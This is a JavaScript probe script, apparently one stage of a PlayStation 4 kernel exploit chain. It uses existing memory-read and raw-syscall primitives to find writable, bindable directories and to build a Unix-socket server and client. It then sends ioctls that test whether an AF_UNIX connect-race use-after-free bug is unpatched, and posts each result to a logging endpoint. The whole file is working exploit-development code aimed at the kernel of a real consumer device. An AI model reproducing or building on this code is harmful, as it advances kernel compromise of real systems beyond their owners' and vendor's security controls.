(function(){
  var r = { stage: "afx-probe" };
  function CK(t, d) {
    try { var x = new XMLHttpRequest();
      x.open("POST", "t", true);
      x.setRequestHeader("Content-Type", "application/x-www-form-urlencoded");
      x.send("PS4-AFX&tag=" + encodeURIComponent(t)
           + "&detail=" + encodeURIComponent(String(d)));
    } catch(e){}
  }
  var e = libkernelBase.add32(off.k__error);
  function E(){ var qq = callAddr(e); return p.read4(new int64(qq.lo, qq.hi))|0; }

  var AF_UNIX = 1, SOCK_STREAM = 1;
  var DIRS = ["/user", "/user/data", "/user/app_temp", "/user/home",
    "/user/web", "/data", "/download0", "/system_tmp", "/tmp",
    "/av_contents", "/mnt/sandbox", "/hostapp", "."];

  var pathBuf = alloc(0x100), sunBuf = alloc(0x100), caBuf = alloc(0x100), valBuf = alloc(8);
  function setCstr(rec, s) {
    rec.u8.fill(0);
    for (var i = 0; i < s.length; i++) rec.u8[i] = s.charCodeAt(i) & 0xff;
  }
  function mkSun(rec, path) {
    rec.u8.fill(0);
    rec.dv.setUint8(0, 2 + path.length + 1);
    rec.dv.setUint8(1, AF_UNIX);
    for (var i = 0; i < path.length; i++) rec.u8[2 + i] = path.charCodeAt(i) & 0xff;
    return 2 + path.length + 1;
  }

  // sweep directories for bind capability
  var bindDir = null, dirResults = [];
  for (var di = 0; di < DIRS.length; di++) {
    var d = DIRS[di];
    setCstr(pathBuf, d + "/afx_test.tmp");
    var fd = sc(5, pathBuf.addr, 0x601, 0x1b6).i32;  // O_WRONLY|O_CREAT|O_TRUNC
    var fileOk = fd >= 0;
    if (fileOk) sc(6, fd);

    var s = sc(97, AF_UNIX, SOCK_STREAM, 0).i32;  // socket
    var bindOk = false;
    if (s >= 0) {
      var alen = mkSun(sunBuf, d + "/afx_test.sock");
      var br = sc(104, s, sunBuf.addr, alen).i32;  // bind
      if (br === 0) { bindOk = true; if (!bindDir) bindDir = d; }
      sc(6, s);  // close
    }
    dirResults.push(d + " file=" + (fileOk ? "OK" : "NO") + " bind=" + (bindOk ? "OK" : "NO"));
  }
  r.dir_sweep = dirResults;
  CK("DIR-SWEEP", dirResults.join(" | "));

  if (!bindDir) {
    r.verdict = "NO BINDABLE DIRECTORY -- AF_UNIX server cannot be hosted";
    CK("VERDICT", r.verdict);
    return JSON.stringify(r, null, 2);
  }
  r.bind_dir = bindDir;
  CK("BIND-DIR", bindDir);

  // create server: socket -> bind -> listen
  var srvPath = bindDir + "/afx_srv.sock";
  var srvAlen = mkSun(sunBuf, srvPath);
  var lst = sc(97, AF_UNIX, SOCK_STREAM, 0).i32;
  var bindRc = sc(104, lst, sunBuf.addr, srvAlen).i32;
  var listenRc = sc(106, lst, 8).i32;
  r.server = { fd: lst, bind: bindRc, listen: listenRc };
  CK("SERVER", "fd=" + lst + " bind=" + bindRc + " listen=" + listenRc);

  // connect a client
  var cliAlen = mkSun(caBuf, srvPath);
  var cli = sc(97, AF_UNIX, SOCK_STREAM, 0).i32;
  var connRc = sc(98, cli, caBuf.addr, cliAlen).i32;
  var srv = -1;
  if (connRc === 0) srv = sc(30, lst, 0, 0).i32;  // accept
  r.client = { fd: cli, connect: connRc, accepted: srv };
  CK("CLIENT", "fd=" + cli + " connect=" + connRc + " accepted=" + srv);

  // test the trigger ioctl 0x80049301 (ungated) and sibling 0x80089304 (gated)
  valBuf.dv.setUint32(0, 1, true);
  var trigSet = sc(54, cli, 0x80049301, valBuf.addr).i32;
  var trigSetE = trigSet !== 0 ? E() : 0;
  valBuf.dv.setUint32(0, 0, true);
  var trigClr = sc(54, cli, 0x80049301, valBuf.addr).i32;
  var trigClrE = trigClr !== 0 ? E() : 0;
  valBuf.dv.setUint32(0, 0, true); valBuf.dv.setUint32(4, 0, true);
  var sibRc = sc(54, cli, 0x80089304, valBuf.addr).i32;
  var sibE = sibRc !== 0 ? E() : 0;

  r.trigger = {
    ioctl_0x80049301_set: { rc: trigSet, errno: trigSetE },
    ioctl_0x80049301_clr: { rc: trigClr, errno: trigClrE },
    ioctl_0x80089304_sib: { rc: sibRc, errno: sibE }
  };
  CK("TRIGGER", "0x80049301 set=" + trigSet + "(e" + trigSetE + ")"
    + " clr=" + trigClr + "(e" + trigClrE + ")"
    + " | 0x80089304=" + sibRc + "(e" + sibE + ")");

  var ungated = trigSet === 0 && trigClr === 0;
  var gated = sibRc !== 0;
  r.differential = { trigger_ungated: ungated, sibling_gated: gated };

  if (srv >= 0) sc(6, srv);
  sc(6, cli);
  sc(6, lst);

  if (ungated && gated) {
    r.verdict = "AF_UNIX CONNECT-RACE UAF IS LIVE on this firmware -- trigger ungated, sibling gated";
  } else if (ungated && !gated) {
    r.verdict = "trigger ungated BUT sibling ALSO ungated -- differential lost, may be patched differently";
  } else {
    r.verdict = "trigger GATED (rc=" + trigSet + " errno=" + trigSetE + ") -- bug is PATCHED on this firmware";
  }
  CK("VERDICT", r.verdict);
  return JSON.stringify(r, null, 2);
})()
